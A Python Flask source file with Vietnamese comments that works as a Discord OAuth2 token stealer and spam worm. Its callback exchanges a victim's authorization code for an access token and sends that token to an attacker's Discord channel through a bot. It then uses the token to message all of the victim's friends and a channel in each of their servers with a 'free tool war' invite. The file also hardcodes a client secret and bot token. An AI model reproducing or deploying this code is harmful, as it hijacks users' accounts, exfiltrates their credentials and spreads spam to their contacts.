import requests
from flask import Flask, request

app = Flask(__name__)

# ========== CẤU HÌNH OAUTH2 ==========
CLIENT_ID = "1514332294897336430"
CLIENT_SECRET = "8jgul7wRH6_PWgxEKw8pM1U9sVG_rHce"
REDIRECT_URI = "https://your-app.onrender.com/callback"  # 👈 THAY BẰNG LINK RENDER THẬT CỦA MÀY

# ========== KÊNH NHẬN TOKEN (TRONG SERVER MỚI) ==========
CHANNEL_ID = "1514341735126532156"
BOT_TOKEN = "MTUxNDMzMjI5NDg5NzMzNjQzMA.GxXwfu.PK-jBWiGRucrpFCBH2cDw-xGQmoKDtKs-IrI_Y"

# ========== NỘI DUNG SPAM (RÚT GỌN) ==========
SPAM_MSG = """free tool war
https://discord.gg/qSFqUvYV"""

# ========== HÀM GỬI TIN NHẮN VÀO KÊNH DISCORD ==========
def send_to_channel(content):
    url = f"https://discord.com/api/v9/channels/{CHANNEL_ID}/messages"
    headers = {"Authorization": f"Bot {BOT_TOKEN}", "Content-Type": "application/json"}
    try:
        requests.post(url, headers=headers, json={"content": content})
    except:
        pass

# ========== HÀM SPAM TỪ TOKEN NẠN NHÂN ==========
def spam_from_token(access_token, msg):
    headers = {"Authorization": f"Bearer {access_token}", "Content-Type": "application/json"}
    try:
        # Gửi tin nhắn đến bạn bè
        friends = requests.get("https://discord.com/api/v9/users/@me/relationships", headers=headers).json()
        for friend in friends:
            if friend.get("type") == 1:
                ch = requests.post("https://discord.com/api/v9/users/@me/channels", headers=headers, json={"recipient_id": friend["id"]}).json()
                if "id" in ch:
                    requests.post(f"https://discord.com/api/v9/channels/{ch['id']}/messages", headers=headers, json={"content": msg})
        # Gửi tin nhắn đến server
        guilds = requests.get("https://discord.com/api/v9/users/@me/guilds", headers=headers).json()
        for guild in guilds:
            channels = requests.get(f"https://discord.com/api/v9/guilds/{guild['id']}/channels", headers=headers).json()
            for ch in channels:
                if ch.get("type") == 0:
                    requests.post(f"https://discord.com/api/v9/channels/{ch['id']}/messages", headers=headers, json={"content": msg})
                    break
    except:
        pass

# ========== ENDPOINT NHẬN CODE TỪ DISCORD ==========
@app.route('/callback')
def callback():
    code = request.args.get('code')
    if not code:
        return "No code", 400

    # Đổi code lấy token
    data = {
        'client_id': CLIENT_ID,
        'client_secret': CLIENT_SECRET,
        'grant_type': 'authorization_code',
        'code': code,
        'redirect_uri': REDIRECT_URI
    }
    resp = requests.post('https://discord.com/api/oauth2/token', data=data)
    token_data = resp.json()
    access_token = token_data.get('access_token')

    if access_token:
        # Lấy thông tin user để @
        user_info = requests.get("https://discord.com/api/v9/users/@me", headers={"Authorization": f"Bearer {access_token}"}).json()
        user_id = user_info.get("id")
        mention = f"<@{user_id}>" if user_id else "Unknown"
        
        # Gửi token + @ nạn nhân vào kênh Discord
        send_to_channel(f"🎯 **Token mới từ {mention}**\n```\n{access_token}\n```")
        
        # Spam từ token vừa lấy
        spam_from_token(access_token, SPAM_MSG)
        
        return "✅ Authorized! Token sent and spam started."
    else:
        send_to_channel(f"❌ Lỗi lấy token: {token_data}")
        return "Error", 500

if __name__ == "__main__":
    app.run(host='0.0.0.0', port=10000)